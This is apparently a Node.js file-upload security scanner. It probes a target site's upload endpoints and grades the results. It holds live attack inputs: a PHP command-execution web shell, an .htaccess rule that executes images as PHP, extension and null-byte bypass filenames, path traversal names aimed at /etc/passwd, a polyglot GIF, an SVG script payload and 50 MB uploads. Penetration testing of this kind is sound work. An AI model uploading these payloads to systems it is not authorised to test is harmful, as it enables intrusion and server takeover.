#!/usr/bin/env node

/**
 * File Upload Security Test
 * Comprehensive test for file upload vulnerabilities
 * 
 * Tests include:
 * 1. Unrestricted File Type Upload
 * 2. MIME Type Validation Bypass
 * 3. File Extension Bypass Techniques
 * 4. Null Byte Injection in Filename
 * 5. Double Extension Bypass
 * 6. Content-Type Header Manipulation
 * 7. Polyglot File Attacks
 * 8. File Size Limit Bypass
 * 9. Directory Traversal in Filename
 * 10. Metadata Stripping
 */

const https = require('https');
const http = require('http');
const { URL } = require('url');
const fs = require('fs');
const path = require('path');

class FileUploadSecurityTester {
    constructor(targetUrl) {
        this.targetUrl = targetUrl;
        this.results = {
            timestamp: new Date().toISOString(),
            target: targetUrl,
            testType: 'File Upload Security Test',
            tests: [],
            summary: { total: 0, passed: 0, failed: 0, warnings: 0, critical: 0 },
            grade: '',
            score: 0,
            vulnerabilities: []
        };
        
        // Common upload endpoints to test
        this.uploadEndpoints = [
            '/upload',
            '/api/upload',
            '/api/files/upload',
            '/api/v1/upload',
            '/file/upload',
            '/files',
            '/attachments',
            '/media/upload',
            '/images/upload',
            '/documents/upload'
        ];
    }

    async runAllTests() {
        console.log('\n╔══════════════════════════════════════════════════════════════════════════╗');
        console.log('║           📁 FILE UPLOAD SECURITY TEST SUITE 📁                          ║');
        console.log('╚══════════════════════════════════════════════════════════════════════════╝\n');
        console.log(`🎯 Target: ${this.targetUrl}\n`);

        // First, discover upload endpoints
        const uploadEndpoint = await this.discoverUploadEndpoint();
        
        if (uploadEndpoint) {
            console.log(`📍 Found upload endpoint: ${uploadEndpoint}\n`);
            
            await this.testUnrestrictedFileTypeUpload(uploadEndpoint);
            await this.testMIMETypeBypass(uploadEndpoint);
            await this.testExtensionBypass(uploadEndpoint);
            await this.testNullByteFilename(uploadEndpoint);
            await this.testDoubleExtension(uploadEndpoint);
            await this.testContentTypeManipulation(uploadEndpoint);
            await this.testPolygotFile(uploadEndpoint);
            await this.testFileSizeLimit(uploadEndpoint);
            await this.testDirectoryTraversal(uploadEndpoint);
            await this.testSVGXSSUpload(uploadEndpoint);
        } else {
            console.log('⚠️ No upload endpoints found, testing common configurations...\n');
            await this.testUploadEndpointDiscovery();
        }

        await this.testUploadFormDetection();

        this.calculateScore();
        this.generateReports();
        
        return this.results;
    }

    async makeRequest(url, options = {}) {
        return new Promise((resolve, reject) => {
            const urlObj = new URL(url);
            const protocol = urlObj.protocol === 'https:' ? https : http;
            
            const requestOptions = {
                method: options.method || 'GET',
                headers: {
                    'User-Agent': 'FileUploadTester/1.0',
                    ...options.headers
                },
                hostname: urlObj.hostname,
                port: urlObj.port || (urlObj.protocol === 'https:' ? 443 : 80),
                path: urlObj.pathname + urlObj.search,
                timeout: 30000, // Increased to 30 seconds
                rejectUnauthorized: false
            };

            const req = protocol.request(requestOptions, (res) => {
                let data = '';
                res.on('data', chunk => data += chunk);
                res.on('end', () => resolve({
                    statusCode: res.statusCode,
                    headers: res.headers,
                    body: data
                }));
            });

            req.on('error', (error) => {
                resolve({ 
                    statusCode: 0,
                    headers: {},
                    body: '',
                    error: error.message,
                    skipped: true
                });
            });
            
            req.on('timeout', () => {
                req.destroy();
                reject(new Error('Request timeout'));
            });

            if (options.body) req.write(options.body);
            req.end();
        });
    }

    createMultipartBody(filename, content, contentType = 'application/octet-stream') {
        const boundary = '----WebKitFormBoundary' + Math.random().toString(36).substr(2);
        const body = [
            `--${boundary}`,
            `Content-Disposition: form-data; name="file"; filename="${filename}"`,
            `Content-Type: ${contentType}`,
            '',
            content,
            `--${boundary}--`,
            ''
        ].join('\r\n');
        
        return { body, boundary };
    }

    async discoverUploadEndpoint() {
        console.log('🔍 Discovering upload endpoints...');
        
        for (const endpoint of this.uploadEndpoints) {
            try {
                const url = new URL(endpoint, this.targetUrl).href;
                
                // Try OPTIONS request
                const optionsRes = await this.makeRequest(url, { method: 'OPTIONS' }).catch(() => null);
                if (optionsRes && optionsRes.statusCode !== 404) {
                    const allow = optionsRes.headers['allow'] || '';
                    if (allow.includes('POST')) {
                        return endpoint;
                    }
                }

                // Try GET request to see if endpoint exists
                const getRes = await this.makeRequest(url).catch(() => null);
                if (getRes && getRes.statusCode !== 404 && getRes.statusCode !== 403) {
                    return endpoint;
                }

                // Try POST with empty body
                const postRes = await this.makeRequest(url, { method: 'POST' }).catch(() => null);
                if (postRes && postRes.statusCode !== 404 && postRes.statusCode !== 405) {
                    return endpoint;
                }
            } catch (e) {
                // Continue
            }
        }
        
        return null;
    }

    // Test 1: Unrestricted File Type Upload
    async testUnrestrictedFileTypeUpload(endpoint) {
        console.log('🔍 Test 1: Unrestricted File Type Upload');
        
        const dangerousFiles = [
            { filename: 'test.php', content: '<?php echo "vulnerable"; ?>', type: 'PHP Script' },
            { filename: 'test.jsp', content: '<% out.println("vulnerable"); %>', type: 'JSP Script' },
            { filename: 'test.asp', content: '<% Response.Write("vulnerable") %>', type: 'ASP Script' },
            { filename: 'test.aspx', content: '<%@ Page Language="C#" %>', type: 'ASPX Script' },
            { filename: 'test.exe', content: 'MZ\x90\x00', type: 'Executable' },
            { filename: 'test.sh', content: '#!/bin/bash\necho vulnerable', type: 'Shell Script' },
            { filename: '.htaccess', content: 'AddType application/x-httpd-php .jpg', type: 'htaccess' }
        ];

        let vulnerableCount = 0;

        for (const file of dangerousFiles) {
            try {
                const url = new URL(endpoint, this.targetUrl).href;
                const { body, boundary } = this.createMultipartBody(file.filename, file.content);
                
                const response = await this.makeRequest(url, {
                    method: 'POST',
                    headers: {
                        'Content-Type': `multipart/form-data; boundary=${boundary}`
                    },
                    body
                });

                if (response.statusCode === 200 || response.statusCode === 201) {
                    // Check if file was actually uploaded
                    if (!response.body.includes('error') && 
                        !response.body.includes('invalid') &&
                        !response.body.includes('not allowed')) {
                        vulnerableCount++;
                        this.results.vulnerabilities.push({
                            type: 'Unrestricted File Upload',
                            severity: 'CRITICAL',
                            filename: file.filename,
                            fileType: file.type,
                            evidence: 'Dangerous file type accepted'
                        });
                    }
                }
            } catch (e) {
                // Continue
            }
        }

        if (vulnerableCount > 0) {
            this.addResult('Unrestricted File Upload', 'CRITICAL',
                `${vulnerableCount} dangerous file types can be uploaded!`, 'critical');
        } else {
            this.addResult('Unrestricted File Upload', 'PASS',
                'Dangerous file types are properly blocked', 'low');
        }
    }

    // Test 2: MIME Type Validation Bypass
    async testMIMETypeBypass(endpoint) {
        console.log('🔍 Test 2: MIME Type Validation Bypass');
        
        // Send PHP content with image MIME type
        const phpContent = '<?php echo "pwned"; ?>';
        const testCases = [
            { filename: 'malicious.php', mimeType: 'image/jpeg' },
            { filename: 'malicious.php', mimeType: 'image/png' },
            { filename: 'malicious.php', mimeType: 'image/gif' },
            { filename: 'malicious.php', mimeType: 'application/pdf' }
        ];

        let vulnerableCount = 0;

        for (const test of testCases) {
            try {
                const url = new URL(endpoint, this.targetUrl).href;
                const { body, boundary } = this.createMultipartBody(
                    test.filename, 
                    phpContent, 
                    test.mimeType
                );
                
                const response = await this.makeRequest(url, {
                    method: 'POST',
                    headers: {
                        'Content-Type': `multipart/form-data; boundary=${boundary}`
                    },
                    body
                });

                if ((response.statusCode === 200 || response.statusCode === 201) &&
                    !response.body.toLowerCase().includes('error') &&
                    !response.body.toLowerCase().includes('invalid')) {
                    vulnerableCount++;
                }
            } catch (e) {
                // Continue
            }
        }

        if (vulnerableCount > 0) {
            this.addResult('MIME Type Bypass', 'CRITICAL',
                `MIME type validation can be bypassed (${vulnerableCount} methods)`, 'critical');
        } else {
            this.addResult('MIME Type Bypass', 'PASS',
                'Server validates actual file content, not just MIME type', 'low');
        }
    }

    // Test 3: Extension Bypass Techniques
    async testExtensionBypass(endpoint) {
        console.log('🔍 Test 3: File Extension Bypass');
        
        const bypassExtensions = [
            'test.php.jpg',
            'test.php;.jpg',
            'test.php%00.jpg',
            'test.php\x00.jpg',
            'test.pHp',
            'test.PHP',
            'test.php5',
            'test.phtml',
            'test.php.xxx',
            'test.php.',
            'test.php::$DATA',
            'test.php%20',
            'test.%70%68%70'  // URL encoded php
        ];

        let vulnerableCount = 0;

        for (const filename of bypassExtensions) {
            try {
                const url = new URL(endpoint, this.targetUrl).href;
                const { body, boundary } = this.createMultipartBody(
                    filename,
                    '<?php echo "test"; ?>',
                    'image/jpeg'
                );
                
                const response = await this.makeRequest(url, {
                    method: 'POST',
                    headers: {
                        'Content-Type': `multipart/form-data; boundary=${boundary}`
                    },
                    body
                });

                if ((response.statusCode === 200 || response.statusCode === 201) &&
                    !response.body.toLowerCase().includes('error')) {
                    vulnerableCount++;
                }
            } catch (e) {
                // Continue
            }
        }

        if (vulnerableCount > 0) {
            this.addResult('Extension Bypass', 'CRITICAL',
                `File extension validation can be bypassed (${vulnerableCount} methods)`, 'critical');
        } else {
            this.addResult('Extension Bypass', 'PASS',
                'Extension bypass techniques are blocked', 'low');
        }
    }

    // Test 4: Null Byte in Filename
    async testNullByteFilename(endpoint) {
        console.log('🔍 Test 4: Null Byte Filename Injection');
        
        const nullByteFilenames = [
            'shell.php%00.jpg',
            'shell.php\x00.jpg',
            'shell.asp%00.jpg'
        ];

        let vulnerable = false;

        for (const filename of nullByteFilenames) {
            try {
                const url = new URL(endpoint, this.targetUrl).href;
                const { body, boundary } = this.createMultipartBody(
                    filename,
                    '<?php system($_GET["cmd"]); ?>',
                    'image/jpeg'
                );
                
                const response = await this.makeRequest(url, {
                    method: 'POST',
                    headers: {
                        'Content-Type': `multipart/form-data; boundary=${boundary}`
                    },
                    body
                });

                if (response.statusCode === 200 || response.statusCode === 201) {
                    if (response.body.includes('.php') || !response.body.includes('error')) {
                        vulnerable = true;
                        break;
                    }
                }
            } catch (e) {
                // Continue
            }
        }

        if (vulnerable) {
            this.addResult('Null Byte Filename', 'CRITICAL',
                'Null byte injection in filename accepted!', 'critical');
        } else {
            this.addResult('Null Byte Filename', 'PASS',
                'Null byte injection properly blocked', 'low');
        }
    }

    // Test 5: Double Extension
    async testDoubleExtension(endpoint) {
        console.log('🔍 Test 5: Double Extension Attack');
        
        const doubleExtensions = [
            'test.jpg.php',
            'test.png.php',
            'test.gif.php',
            'test.pdf.php'
        ];

        let vulnerableCount = 0;

        for (const filename of doubleExtensions) {
            try {
                const url = new URL(endpoint, this.targetUrl).href;
                const { body, boundary } = this.createMultipartBody(
                    filename,
                    '<?php phpinfo(); ?>',
                    'image/jpeg'
                );
                
                const response = await this.makeRequest(url, {
                    method: 'POST',
                    headers: {
                        'Content-Type': `multipart/form-data; boundary=${boundary}`
                    },
                    body
                });

                if ((response.statusCode === 200 || response.statusCode === 201) &&
                    !response.body.toLowerCase().includes('error')) {
                    vulnerableCount++;
                }
            } catch (e) {
                // Continue
            }
        }

        if (vulnerableCount > 0) {
            this.addResult('Double Extension', 'FAIL',
                `Double extension bypass possible (${vulnerableCount} variants)`, 'high');
        } else {
            this.addResult('Double Extension', 'PASS',
                'Double extension attacks blocked', 'low');
        }
    }

    // Test 6: Content-Type Header Manipulation
    async testContentTypeManipulation(endpoint) {
        console.log('🔍 Test 6: Content-Type Header Manipulation');
        
        // Try various content type manipulations
        const manipulations = [
            'image/jpeg; charset=php',
            'text/html; boundary=something',
            'application/x-php',
            'multipart/x-mixed-replace'
        ];

        let vulnerableCount = 0;

        for (const contentType of manipulations) {
            try {
                const url = new URL(endpoint, this.targetUrl).href;
                const { body, boundary } = this.createMultipartBody(
                    'test.jpg',
                    '<?php echo "test"; ?>',
                    contentType
                );
                
                const response = await this.makeRequest(url, {
                    method: 'POST',
                    headers: {
                        'Content-Type': `multipart/form-data; boundary=${boundary}`
                    },
                    body
                });

                if (response.statusCode === 200 || response.statusCode === 201) {
                    vulnerableCount++;
                }
            } catch (e) {
                // Continue
            }
        }

        if (vulnerableCount > manipulations.length / 2) {
            this.addResult('Content-Type Manipulation', 'WARNING',
                'Some content type manipulations accepted', 'medium');
        } else {
            this.addResult('Content-Type Manipulation', 'PASS',
                'Content-Type properly validated', 'low');
        }
    }

    // Test 7: Polyglot File
    async testPolygotFile(endpoint) {
        console.log('🔍 Test 7: Polyglot File Attack');
        
        // GIF89a header + PHP code
        const polyglotContent = 'GIF89a<?php echo "pwned"; ?>';
        
        try {
            const url = new URL(endpoint, this.targetUrl).href;
            const { body, boundary } = this.createMultipartBody(
                'polyglot.gif',
                polyglotContent,
                'image/gif'
            );
            
            const response = await this.makeRequest(url, {
                method: 'POST',
                headers: {
                    'Content-Type': `multipart/form-data; boundary=${boundary}`
                },
                body
            });

            if ((response.statusCode === 200 || response.statusCode === 201) &&
                !response.body.toLowerCase().includes('error')) {
                this.addResult('Polyglot File', 'WARNING',
                    'Polyglot files accepted - could contain hidden code', 'high');
            } else {
                this.addResult('Polyglot File', 'PASS',
                    'Polyglot files properly handled', 'low');
            }
        } catch (e) {
            this.addResult('Polyglot File', 'INFO',
                'Could not test polyglot files', 'low');
        }
    }

    // Test 8: File Size Limit
    async testFileSizeLimit(endpoint) {
        console.log('🔍 Test 8: File Size Limit Check');
        
        // Test with progressively larger files
        const sizes = [1, 5, 10, 50]; // MB
        let maxAccepted = 0;

        for (const sizeMB of sizes) {
            try {
                const content = 'A'.repeat(sizeMB * 1024 * 1024);
                const url = new URL(endpoint, this.targetUrl).href;
                const { body, boundary } = this.createMultipartBody(
                    'large_file.txt',
                    content,
                    'text/plain'
                );
                
                const response = await this.makeRequest(url, {
                    method: 'POST',
                    headers: {
                        'Content-Type': `multipart/form-data; boundary=${boundary}`
                    },
                    body
                });

                if (response.statusCode === 200 || response.statusCode === 201) {
                    maxAccepted = sizeMB;
                }
            } catch (e) {
                break;
            }
        }

        if (maxAccepted >= 50) {
            this.addResult('File Size Limit', 'WARNING',
                `Very large files accepted (${maxAccepted}MB+) - DoS risk`, 'medium');
        } else if (maxAccepted > 0) {
            this.addResult('File Size Limit', 'INFO',
                `Max file size appears to be around ${maxAccepted}MB`, 'low');
        } else {
            this.addResult('File Size Limit', 'PASS',
                'File size limits properly enforced', 'low');
        }
    }

    // Test 9: Directory Traversal in Filename
    async testDirectoryTraversal(endpoint) {
        console.log('🔍 Test 9: Directory Traversal in Filename');
        
        const traversalFilenames = [
            '../../../etc/passwd',
            '..\\..\\..\\windows\\win.ini',
            '....//....//test.php',
            '%2e%2e%2f%2e%2e%2ftest.php',
            'test/../../../shell.php'
        ];

        let vulnerableCount = 0;

        for (const filename of traversalFilenames) {
            try {
                const url = new URL(endpoint, this.targetUrl).href;
                const { body, boundary } = this.createMultipartBody(
                    filename,
                    'test content',
                    'text/plain'
                );
                
                const response = await this.makeRequest(url, {
                    method: 'POST',
                    headers: {
                        'Content-Type': `multipart/form-data; boundary=${boundary}`
                    },
                    body
                });

                if ((response.statusCode === 200 || response.statusCode === 201) &&
                    !response.body.includes('invalid') &&
                    !response.body.includes('error')) {
                    vulnerableCount++;
                }
            } catch (e) {
                // Continue
            }
        }

        if (vulnerableCount > 0) {
            this.addResult('Directory Traversal', 'CRITICAL',
                `Directory traversal in filename possible (${vulnerableCount} methods)`, 'critical');
        } else {
            this.addResult('Directory Traversal', 'PASS',
                'Filename sanitization prevents directory traversal', 'low');
        }
    }

    // Test 10: SVG XSS Upload
    async testSVGXSSUpload(endpoint) {
        console.log('🔍 Test 10: SVG XSS Upload');
        
        const svgXSS = `<?xml version="1.0" encoding="UTF-8"?>
<svg xmlns="http://www.w3.org/2000/svg" onload="alert('XSS')">
  <script>alert('XSS')</script>
</svg>`;

        try {
            const url = new URL(endpoint, this.targetUrl).href;
            const { body, boundary } = this.createMultipartBody(
                'test.svg',
                svgXSS,
                'image/svg+xml'
            );
            
            const response = await this.makeRequest(url, {
                method: 'POST',
                headers: {
                    'Content-Type': `multipart/form-data; boundary=${boundary}`
                },
                body
            });

            if ((response.statusCode === 200 || response.statusCode === 201) &&
                !response.body.toLowerCase().includes('error')) {
                this.addResult('SVG XSS Upload', 'WARNING',
                    'SVG files with scripts can be uploaded - XSS risk', 'high');
            } else {
                this.addResult('SVG XSS Upload', 'PASS',
                    'SVG files with scripts are blocked', 'low');
            }
        } catch (e) {
            this.addResult('SVG XSS Upload', 'INFO',
                'Could not test SVG XSS upload', 'low');
        }
    }

    async testUploadEndpointDiscovery() {
        console.log('🔍 Testing: Upload Endpoint Discovery');
        
        let foundEndpoints = [];
        
        for (const endpoint of this.uploadEndpoints) {
            try {
                const url = new URL(endpoint, this.targetUrl).href;
                const response = await this.makeRequest(url, { method: 'OPTIONS' }).catch(() => null);
                
                if (response && response.statusCode !== 404) {
                    foundEndpoints.push(endpoint);
                }
            } catch (e) {
                // Continue
            }
        }

        if (foundEndpoints.length > 0) {
            this.addResult('Upload Endpoint Discovery', 'INFO',
                `Found ${foundEndpoints.length} potential upload endpoint(s): ${foundEndpoints.join(', ')}`, 'low');
        } else {
            this.addResult('Upload Endpoint Discovery', 'INFO',
                'No standard upload endpoints discovered', 'low');
        }
    }

    async testUploadFormDetection() {
        console.log('🔍 Testing: Upload Form Detection in HTML');
        
        try {
            const response = await this.makeRequest(this.targetUrl);
            
            const hasFileInput = response.body.includes('type="file"') || 
                                 response.body.includes("type='file'") ||
                                 response.body.includes('enctype="multipart/form-data"');

            if (hasFileInput) {
                this.addResult('Upload Form Detection', 'INFO',
                    'File upload form detected in page - verify security controls', 'low');
            } else {
                this.addResult('Upload Form Detection', 'INFO',
                    'No file upload forms detected on main page', 'low');
            }
        } catch (e) {
            this.addResult('Upload Form Detection', 'ERROR', e.message, 'low');
        }
    }

    addResult(testName, status, message, severity, details = '') {
        this.results.tests.push({
            test: testName,
            status,
            message,
            severity,
            details,
            timestamp: new Date().toISOString()
        });
        
        this.results.summary.total++;
        
        switch (status) {
            case 'PASS': this.results.summary.passed++; break;
            case 'FAIL':
            case 'CRITICAL':
                this.results.summary.failed++;
                if (status === 'CRITICAL') this.results.summary.critical++;
                break;
            case 'WARNING': this.results.summary.warnings++; break;
        }

        const icons = {
            'PASS': '✅', 'FAIL': '❌', 'CRITICAL': '🚨',
            'WARNING': '⚠️', 'INFO': 'ℹ️', 'ERROR': '💥'
        };
        
        console.log(`   ${icons[status] || '•'} ${testName}: ${message}\n`);
    }

    calculateScore() {
        const { passed, failed, warnings, total, critical } = this.results.summary;
        
        let score = 100;
        score -= critical * 30;
        score -= (failed - critical) * 15;
        score -= warnings * 5;
        
        this.results.score = Math.max(0, Math.min(100, Math.round(score)));

        if (critical > 0) this.results.grade = 'F';
        else if (this.results.score >= 90) this.results.grade = 'A';
        else if (this.results.score >= 80) this.results.grade = 'B';
        else if (this.results.score >= 70) this.results.grade = 'C';
        else if (this.results.score >= 60) this.results.grade = 'D';
        else this.results.grade = 'F';

        console.log('═'.repeat(75));
        console.log('                    FILE UPLOAD SECURITY TEST SUMMARY                     ');
        console.log('═'.repeat(75) + '\n');
        console.log(`   📊 Score: ${this.results.score}/100 | 🏆 Grade: ${this.results.grade}`);
        console.log(`   ✅ Passed: ${passed} | ❌ Failed: ${failed} (${critical} critical) | ⚠️ Warnings: ${warnings}\n`);
    }

    generateReports() {
        const timestamp = new Date().toISOString().replace(/[:.]/g, '-');
        const reportsDir = path.join(__dirname, '../../reports/comprehensive-scan');
        
        if (!fs.existsSync(reportsDir)) {
            fs.mkdirSync(reportsDir, { recursive: true });
        }

        const jsonPath = path.join(reportsDir, `file-upload-security-${timestamp}.json`);
        fs.writeFileSync(jsonPath, JSON.stringify(this.results, null, 2));
        console.log(`   📄 Report: ${jsonPath}\n`);
    }
}

if (require.main === module) {
    const targetUrl = process.argv[2];
    if (!targetUrl) {
        console.error('Usage: node file-upload-security-test.js <target-url>');
        process.exit(1);
    }
    new FileUploadSecurityTester(targetUrl).runAllTests().catch(console.error);
}

module.exports = FileUploadSecurityTester;

